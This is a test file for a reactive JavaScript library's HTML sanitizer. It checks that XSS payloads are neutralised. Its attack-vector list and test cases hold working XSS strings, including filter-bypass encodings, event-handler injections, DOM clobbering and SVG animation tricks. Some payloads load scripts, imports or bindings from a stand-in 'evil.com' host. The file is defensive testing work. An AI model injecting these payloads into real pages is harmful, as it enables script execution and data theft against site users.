import { afterEach, describe, expect, it } from 'vitest';
import $ from '@/index';
import { isDangerousCssValue, isDangerousUrl, sanitizeCache, sanitizeHtml } from '@/utils/sanitize';

// ─── Security Test Kit ───────────────────────────────────────────────────────

/**
 * Security Testing Harness.
 * Verifies the sanitization layer via reactive state bindings.
 */
const TestKit = {
  async sanitize(html: string): Promise<string> {
    const value = $.atom(html);
    const $element = $('<div>').atomHtml(value);
    await $.nextTick();
    const result = $element.html();
    $element.atomUnbind();
    return result;
  },

  async sanitizeUpdate(initial: string, update: string): Promise<string> {
    const value = $.atom(initial);
    const $element = $('<div>').appendTo(document.body).atomHtml(value);
    await $.nextTick();
    value.value = update;
    await $.nextTick();
    const result = $element.html();
    $element.atomUnbind();
    $element.remove();
    return result;
  },

  async isUrlBlocked(attr: string, url: string): Promise<boolean> {
    const $element = $('<a>').atomAttr(attr, $.atom(url));
    await $.nextTick();
    const value = $element.attr(attr);
    $element.atomUnbind();
    return value === undefined || value === 'data-unsafe-protocol:';
  },

  async isCssBlocked(prop: string, value: string): Promise<boolean> {
    const $element = $('<div>').atomCss(prop, $.atom(value));
    await $.nextTick();
    const style = $element[0]?.style.getPropertyValue(prop);
    $element.atomUnbind();
    return style === '' || style === 'data-unsafe-css:';
  },
};

// ─── Attack Vectors ──────────────────────────────────────────────────────────

const ATTACK_VECTORS = {
  TAGS: [
    { payload: '<script>alert(1)</script>', target: 'script', type: 'standard script' },
    { payload: '<ScRiPt>alert(1)</ScRiPt>', target: 'script', type: 'case-swapped script' },
    {
      payload: '<script/src="http://evil.com/x.js"></script>',
      target: 'script',
      type: 'malformed opening tag',
    },
    {
      payload: '<iframe src="javascript:alert(1)"></iframe>',
      target: 'iframe',
      type: 'active iframe',
    },
    {
      payload: '<object data="javascript:alert(1)"></object>',
      target: 'object',
      type: 'malicious object',
    },
    {
      payload: '<embed src="javascript:alert(1)"></embed>',
      target: 'embed',
      type: 'malicious embed',
    },
    {
      payload: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
      target: 'meta',
      type: 'meta refresh redirect',
    },
    { payload: '<base href="javascript:alert(1)//">', target: 'base', type: 'base url hijack' },
    {
      payload: '<link rel="import" href="http://evil.com/xss.html">',
      target: 'link',
      type: 'html import',
    },
    {
      payload: '<style>@import "http://evil.com/xss.css";</style>',
      target: 'style',
      type: 'css import',
    },
    {
      payload: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
      target: 'noscript',
      type: 'noscript breakout',
    },
  ],
  EVENT_HANDLERS: [
    { payload: '<img src=x onerror=alert(1)>', handler: 'onerror' },
    { payload: '<div onmouseover="alert(1)">Test</div>', handler: 'onmouseover' },
    { payload: '<button onclick = "alert(1)">Click</button>', handler: 'onclick' },
    { payload: '<input onblur\n=\nalert(1)>', handler: 'onblur' },
    { payload: '<details ontoggle=alert(1)>', handler: 'ontoggle' },
    { payload: '<video><source onerror=alert(1)>', handler: 'onerror' },
    { payload: '<svg onload=alert(1)>', handler: 'onload' },
  ],
  PROTOCOLS: [
    { raw: 'javascript:alert(1)', desc: 'standard' },
    { raw: 'java\0script:alert(1)', desc: 'null-byte injection' },
    { raw: 'j a v a s c r i p t :alert(1)', desc: 'whitespace bypass' },
    { raw: 'javascript&colon;alert(1)', desc: 'html entity encoding' },
    { raw: 'vbscript:msgbox(1)', desc: 'legacy vbscript' },
    {
      raw: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      desc: 'malicious data-uri',
    },
  ],
};

// ─── Security Specification ──────────────────────────────────────────────────

describe('Atom-Effect: Security Specification', () => {
  afterEach(() => {
    document.body.innerHTML = '';
  });

  describe('Structural Isolation: Tag Neutralization', () => {
    it.each(ATTACK_VECTORS.TAGS)('should neutralize $type tags', async ({ payload, target }) => {
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).not.toContain(`<${target}`);
      expect(result).toContain('<span');
    });

    it('should handle deeply nested and recursive malicious tag structures', async () => {
      const payload = '<div><script>alert(1)</script><iframe><form></form></iframe></div>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).not.toMatch(/<(script|iframe|form)/);
      expect(result).toContain('alert(1)');
      expect(result).toContain('<span');
    });

    it('should sanitize content inside inert <template> elements recursively', async () => {
      const payload = '<template><div><template><script>1</script></template></div></template>';
      const result = await TestKit.sanitize(payload);
      expect(result).toContain('<template>');
      expect(result).not.toContain('<script');
      expect(result).toContain('<span');
    });
  });

  describe('Attribute Hardening: Event Handler Scrubbing', () => {
    it.each(ATTACK_VECTORS.EVENT_HANDLERS)(
      'should strip $handler from elements',
      async ({ payload, handler }) => {
        const result = (await TestKit.sanitize(payload)).toLowerCase();
        expect(result).not.toContain(`${handler}=`);
        expect(result).toContain('data-unsafe-attr=');
      }
    );

    it('should preserve original attribute order when multiple handlers are scrubbed', async () => {
      const payload = '<div onclick="a()" onmouseover="b()" onmouseenter="c()"></div>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).toContain('data-unsafe-attr="onclick,onmouseover,onmouseenter"');
    });

    it('should prevent DOM Clobbering via sensitive attribute names', async () => {
      const cases: Array<[string, string]> = [
        ['<form><input id="attributes"></form>', 'id="attributes"'],
        ['<img id="tagName">', 'id="tagname"'],
        ['<iframe name="nodeName"></iframe>', 'name="nodename"'],
      ];
      for (const [payload, forbiddenAttr] of cases) {
        const result = (await TestKit.sanitize(payload)).toLowerCase();
        expect(result).not.toContain(forbiddenAttr);
      }
    });

    it('should bypass shadowed host document methods during sanitization', () => {
      sanitizeCache.clear();
      const documentObject = document as Document & Record<string, unknown>;
      const originalCreateElement = Object.getOwnPropertyDescriptor(document, 'createElement');
      const originalCreateTreeWalker = Object.getOwnPropertyDescriptor(
        document,
        'createTreeWalker'
      );

      Object.defineProperty(documentObject, 'createElement', {
        configurable: true,
        value: () => {
          throw new Error('shadowed createElement');
        },
      });
      Object.defineProperty(documentObject, 'createTreeWalker', {
        configurable: true,
        value: () => {
          throw new Error('shadowed createTreeWalker');
        },
      });

      try {
        expect(sanitizeHtml('<img src="native-prototype-test">')).toContain(
          '<img src="native-prototype-test">'
        );
      } finally {
        if (originalCreateElement) {
          Object.defineProperty(documentObject, 'createElement', originalCreateElement);
        } else {
          Reflect.deleteProperty(documentObject, 'createElement');
        }
        if (originalCreateTreeWalker) {
          Object.defineProperty(documentObject, 'createTreeWalker', originalCreateTreeWalker);
        } else {
          Reflect.deleteProperty(documentObject, 'createTreeWalker');
        }
      }
    });
  });

  describe('URI Enforcement: Protocol Security', () => {
    it.each(ATTACK_VECTORS.PROTOCOLS)('should block $desc protocol bypasses', async ({ raw }) => {
      const result = (await TestKit.sanitize(`<a href="${raw}"></a>`)).toLowerCase();
      expect(result).not.toContain(raw.replace(/\s+/g, ''));
      expect(result).toContain('data-unsafe-protocol:');
    });

    it('should enforce security on all registered URL-sinks', async () => {
      const sinks = ['href', 'src', 'action', 'formaction', 'data', 'poster', 'xlink:href'];
      for (const sink of sinks) {
        const isBlocked = await TestKit.isUrlBlocked(sink, 'javascript:alert(1)');
        expect(isBlocked, `URI should be blocked for sink: ${sink}`).toBe(true);
      }
    });

    it('Regression: should block double-encoded HTML entity bypass', async () => {
      const payload = '<a href="&#x26;#x6A;avascript:1"></a>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).not.toContain('javascript');
    });

    it('should handle srcset attribute sanitization', async () => {
      // Safe srcset
      const safeSrcset = await TestKit.sanitize('<img srcset="safe.png 1x, safe2.png 2x">');
      expect(safeSrcset).toContain('srcset="safe.png 1x, safe2.png 2x"');

      // Dangerous srcset
      const dangerousSrcset = await TestKit.sanitize(
        '<img srcset="javascript:alert(1) 1x, safe.png 2x">'
      );
      expect(dangerousSrcset).toContain('srcset="data-unsafe-protocol: 1x, safe.png 2x"');

      // Empty and multiple spaces
      const spaceySrcset = await TestKit.sanitize(
        '<img srcset="  safe.png   1x , , safe2.png 2x ">'
      );
      expect(spaceySrcset).toContain('srcset="safe.png 1x,  , safe2.png 2x"');
    });
  });

  describe('Style Hardening: CSS-based Attack Prevention', () => {
    it('should strip dangerous CSS patterns while preserving safe declarations', async () => {
      const payload =
        '<div style="color: red; background: url(javascript:1); font-size: 12px;"></div>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).toContain('color: red');
      expect(result).toContain('font-size: 12px');
      expect(result).not.toContain('javascript');
    });

    it('should detect and block platform-specific dangerous CSS properties', async () => {
      const patterns = [
        ['background', 'url(javascript:alert(1))'],
        ['width', 'expression(alert(1))'],
        ['-moz-binding', 'url(https://evil.com/xbl)'],
      ] as const;
      for (const [prop, value] of patterns) {
        const isBlocked = await TestKit.isCssBlocked(prop, value);
        expect(isBlocked, `CSS property "${prop}" should block value: ${value}`).toBe(true);
      }
    });

    it('Regression: should prevent attribute injection via quote smuggling in style strings', async () => {
      const payload = '<div style="font-family: \'url("javascript:alert(1)")\'"></div>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).not.toContain('javascript');
    });

    it('should set style to data-unsafe-css when no safe styles remain', async () => {
      const result = await TestKit.sanitize(
        '<div style="background: url(javascript:alert(1))"></div>'
      );
      expect(result).toContain('style="data-unsafe-css:"');
    });

    it('should neutralize dangerous CSS inside style element and handle empty style element', async () => {
      const dangerous = '<style>body { background: url(javascript:alert(1)); }</style>';
      expect(await TestKit.sanitize(dangerous)).toContain('<span>/* blocked */</span>');

      const empty = '<style></style>';
      expect(await TestKit.sanitize(empty)).toContain('<span></span>');
    });

    it('should return false for isDangerousCssValue with invalid input or out of range numeric entities', () => {
      expect(isDangerousCssValue(null)).toBe(false);
      expect(isDangerousCssValue('&#x120000;color:red')).toBe(false);
    });
  });

  describe('Edge Cases & Regression Lab', () => {
    it('should correctly sanitize foreign XML-based contexts (SVG/MathML)', async () => {
      const svg = '<svg><a xlink:href="javascript:1"><rect fill="url(javascript:2)" /></a></svg>';
      const result = (await TestKit.sanitize(svg)).toLowerCase();
      expect(result).not.toContain('javascript');
    });

    it('Regression: should neutralize HTML tags hidden within text content', async () => {
      const payload = '<div>&lt;script&gt;alert(1)&lt;/script&gt;</div>';
      const result = (await TestKit.sanitize(payload)).toLowerCase();
      expect(result).not.toContain('&lt;script');
      expect(result).toContain('<span');
      expect(result).toMatch(/\[script\]/);
    });

    it('should maintain srcdoc integrity while recursively sanitizing internal scripts', async () => {
      const safePayload = '<iframe srcdoc="&lt;b&gt;test&lt;/b&gt; &quot;quote&quot;"></iframe>';
      const safeResult = await TestKit.sanitize(safePayload);
      expect(safeResult).toContain('srcdoc="');
      expect(safeResult).toContain('&lt;b&gt;test&lt;/b&gt;');
      expect(safeResult).toContain('&quot;quote&quot;');

      const scriptPayload = '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>';
      const scriptResult = (await TestKit.sanitize(scriptPayload)).toLowerCase();
      expect(scriptResult).not.toContain('<script');
      expect(scriptResult).toContain('&lt;span');
    });

    it('should preserve comment separators and filter dangerous tags', () => {
      expect(sanitizeHtml('<div>A</div><!--sep--><span>B</span>')).toContain('<!--sep-->');

      const combined = ['<p>1</p>', '<p>2</p>', '<p>3</p>'].join('<!--sep-->');
      expect(sanitizeHtml(combined).split('<!--sep-->')).toHaveLength(3);

      const xssPayload =
        '<div>Safe</div><!--sep--><script>alert(1)</script><!--sep--><span>OK</span>';
      const fragments = sanitizeHtml(xssPayload).split('<!--sep-->');

      expect(fragments).toHaveLength(3);
      expect(fragments[1]).not.toContain('script');
      expect(fragments[2]).toContain('OK');
    });

    it('should sanitize dynamic updates via atoms (Reactive Integration)', async () => {
      const result = await TestKit.sanitizeUpdate('<b>Safe</b>', '<img src=x onerror=alert(1)>');
      expect(result).not.toContain('onerror=');
      expect(result).toContain('data-unsafe-attr="onerror"');
    });

    it('should return empty string for falsy HTML inputs', () => {
      expect(sanitizeHtml(null)).toBe('');
      expect(sanitizeHtml(undefined)).toBe('');
      expect(sanitizeHtml('')).toBe('');
    });

    it('should handle SVG sensitive SMIL/animation attributes', async () => {
      const payload1 =
        '<animate attributeName="onmouseover" from="javascript:alert(1)" to="safe" />';
      const result1 = await TestKit.sanitize(payload1);
      expect(result1).not.toContain('attributeName');
      expect(result1).not.toContain('from');

      const payload2 = '<animate attributeName="href" from="onclick" to="javascript:alert(2)" />';
      const result2 = await TestKit.sanitize(payload2);
      expect(result2).not.toContain('attributeName');
      expect(result2).not.toContain('from');
      expect(result2).not.toContain('to');

      const payloadUpper = '<animate attributeName="ONCLICK" values="alert(1)" />';
      const resultUpper = await TestKit.sanitize(payloadUpper);
      expect(resultUpper).not.toContain('attributeName');

      const payloadPadded = '<animate attributeName="  onclick  " values="alert(1)" />';
      const resultPadded = await TestKit.sanitize(payloadPadded);
      expect(resultPadded).not.toContain('attributeName');
    });

    it('should detect multi-url and spaced expression() in CSS style attributes', async () => {
      const payloadMulti =
        "<div style=\"background-image: url('safe.png'), url('javascript:alert(1)')\">test</div>";
      const resultMulti = await TestKit.sanitize(payloadMulti);
      expect(resultMulti).toContain('data-unsafe-css:');

      const payloadSpaced = '<div style="width: expression (alert(1))">test</div>';
      const resultSpaced = await TestKit.sanitize(payloadSpaced);
      expect(resultSpaced).toContain('data-unsafe-css:');
    });

    it('should not crash on __proto__ or bypass isDangerousContent on constructor attributes', () => {
      sanitizeCache.clear();
      expect(sanitizeHtml('<div __proto__="x">ok</div>')).toBe('<div __proto__="x">ok</div>');

      const constructorResult = sanitizeHtml('<div constructor="javascript:alert(1)">ok</div>');
      expect(constructorResult).toBe('<div>ok</div>');
      expect(constructorResult).not.toContain('javascript');
    });

    it('should validate srcset candidate URLs in isDangerousUrl', () => {
      expect(isDangerousUrl('srcset', 'javascript:alert(1) 1x')).toBe(true);
      expect(isDangerousUrl('srcset', 'safe.png 1x, javascript:alert(1) 2x')).toBe(true);
      expect(
        isDangerousUrl('SRCSET', '  safe.png 1x , data:text/html,<script>1</script> 2x ')
      ).toBe(true);
      expect(isDangerousUrl('srcset', 'safe.png 1x, https://example.com/a.png 2x')).toBe(false);
    });

    it('should fail closed when required native DOM operations are unavailable', async () => {
      const globalRecord = globalThis as Record<string, unknown>;
      const originalTreeWalker = Object.getOwnPropertyDescriptor(globalRecord, 'TreeWalker');
      const originalDocument = Object.getOwnPropertyDescriptor(globalRecord, 'Document');
      const loadFreshSanitize = (tag: string) =>
        import(
          /* @vite-ignore */ new URL(`../../src/utils/sanitize.ts?${tag}`, import.meta.url).href
        ) as Promise<typeof import('@/utils/sanitize')>;

      try {
        Object.defineProperty(globalRecord, 'TreeWalker', {
          configurable: true,
          value: undefined,
        });
        const withoutWalker = await loadFreshSanitize('no-walker');
        const payload = '<script>alert(1)</script><img src=x onerror=alert(1)>';
        expect(() => withoutWalker.sanitizeHtml(payload)).toThrow(TypeError);
        expect(withoutWalker.sanitizeCache.has(payload)).toBe(false);

        if (originalTreeWalker) {
          Object.defineProperty(globalRecord, 'TreeWalker', originalTreeWalker);
        }
        Object.defineProperty(globalRecord, 'Document', {
          configurable: true,
          value: undefined,
        });
        const withoutDocument = await loadFreshSanitize('no-document');
        expect(() => withoutDocument.sanitizeHtml('<p>Hello</p>')).toThrow(TypeError);
        expect(withoutDocument.sanitizeCache.has('<p>Hello</p>')).toBe(false);
      } finally {
        if (originalTreeWalker) {
          Object.defineProperty(globalRecord, 'TreeWalker', originalTreeWalker);
        } else {
          Reflect.deleteProperty(globalRecord, 'TreeWalker');
        }
        if (originalDocument) {
          Object.defineProperty(globalRecord, 'Document', originalDocument);
        } else {
          Reflect.deleteProperty(globalRecord, 'Document');
        }
      }
    });
  });

  describe('sanitizeCache FIFO eviction strategy', () => {
    it('evicts the oldest insertion even if it was recently read', () => {
      // Clear cache first to have a clean state
      sanitizeCache.clear();

      // Generate 1000 cache entries
      for (let i = 0; i < 1000; i++) {
        sanitizeHtml(`<div>Template ${i}</div>`);
      }
      expect(sanitizeCache.size).toBe(1000);
      expect(sanitizeCache.has('<div>Template 0</div>')).toBe(true);
      expect(sanitizeHtml('<div>Template 0</div>')).toBe('<div>Template 0</div>');

      // Add one more entry (1001st) to trigger eviction
      sanitizeHtml('<div>Template 1000</div>');
      expect(sanitizeCache.size).toBe(1000);
      // The oldest entry ('<div>Template 0</div>') should be evicted
      expect(sanitizeCache.has('<div>Template 0</div>')).toBe(false);
      // The new entry should be present
      expect(sanitizeCache.has('<div>Template 1000</div>')).toBe(true);
    });
  });
});
